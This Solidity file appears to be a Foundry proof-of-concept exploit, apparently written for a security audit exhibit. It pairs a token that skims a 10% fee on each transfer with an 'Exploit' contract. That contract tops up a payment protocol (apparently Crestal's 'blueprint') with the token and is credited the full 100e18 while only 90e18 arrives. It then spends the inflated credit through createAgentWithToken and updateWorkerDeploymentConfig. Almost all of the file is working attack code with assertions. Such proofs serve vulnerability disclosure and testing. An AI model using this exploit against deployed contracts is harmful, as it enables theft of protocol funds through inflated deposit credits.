// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FeeToken_9020_L03_r4 {
    string public name = "Fee Token";
    string public symbol = "FEE";
    uint8 public decimals = 18;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
        emit Transfer(address(0), to, amount);
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        _move(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 allowed = allowance[from][msg.sender];
        require(allowed >= amount, "allowance");
        allowance[from][msg.sender] = allowed - amount;
        _move(from, to, amount);
        return true;
    }

    function _move(address from, address to, uint256 amount) internal {
        require(balanceOf[from] >= amount, "balance");
        balanceOf[from] -= amount;
        uint256 received = amount * 9 / 10; // 10% fee skimmed
        balanceOf[to] += received;
        totalSupply -= amount - received;
        emit Transfer(from, to, received);
    }
}

contract Exploit_9020_L03_r4 is ExhibitHarness {
    FeeToken_9020_L03_r4 feeToken;
    address attacker = makeAddr("attacker");
    address worker = makeAddr("worker");
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    bytes32 projId = bytes32(uint256(0xdeadbeef1));
    string prop = "proposal";
    string url = "https://app.crestal.network";

    function _setup() private {
        feeToken = new FeeToken_9020_L03_r4();
        feeToken.mint(attacker, 1_000e18);
        blueprint.addPaymentAddress(address(feeToken));
        blueprint.setUpdateCreateAgentTokenCost(address(feeToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_fee_on_transfer_token", 1);
        _setup();
        _attacker(attacker);
        _measureToken(address(feeToken));
        _protocol(address(blueprint));

        // 1) inflate userTopUpMp: request 100e18, protocol receives only 90e18
        vm.startPrank(attacker);
        feeToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(feeToken), 100e18);
        vm.stopPrank();

        uint256 credited = blueprint.userTopUpMp(attacker, address(feeToken));
        uint256 received = feeToken.balanceOf(feeWallet);
        assertTrue(credited > received, "no accounting inflation");
        assertEq(credited, 100e18, "credit not full amount");
        assertEq(received, 90e18, "fee wallet received full amount?");

        // 2) create a real request and have a worker pick it up
        vm.startPrank(attacker);
        bytes32 reqId = blueprint.createAgentWithToken(projId, prop, address(0), url, address(feeToken));
        vm.stopPrank();
        vm.prank(worker);
        blueprint.submitDeploymentRequest(projId, reqId);

        // 3) call updateWorkerDeploymentConfig and check whether it consumes the inflated credit
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfig(address(feeToken), projId, reqId, "newConfig");

        // Claimed harmful outcome: updateWorkerDeploymentConfigCommon trusts/debits the inflated
        // userTopUpMp credit. If it does not, the vulnerability does not exist and this fails.
        uint256 creditedAfter = blueprint.userTopUpMp(attacker, address(feeToken));
        assertEq(creditedAfter, 0, "userTopUpMp not consumed by updateWorkerDeploymentConfig");
    }
}
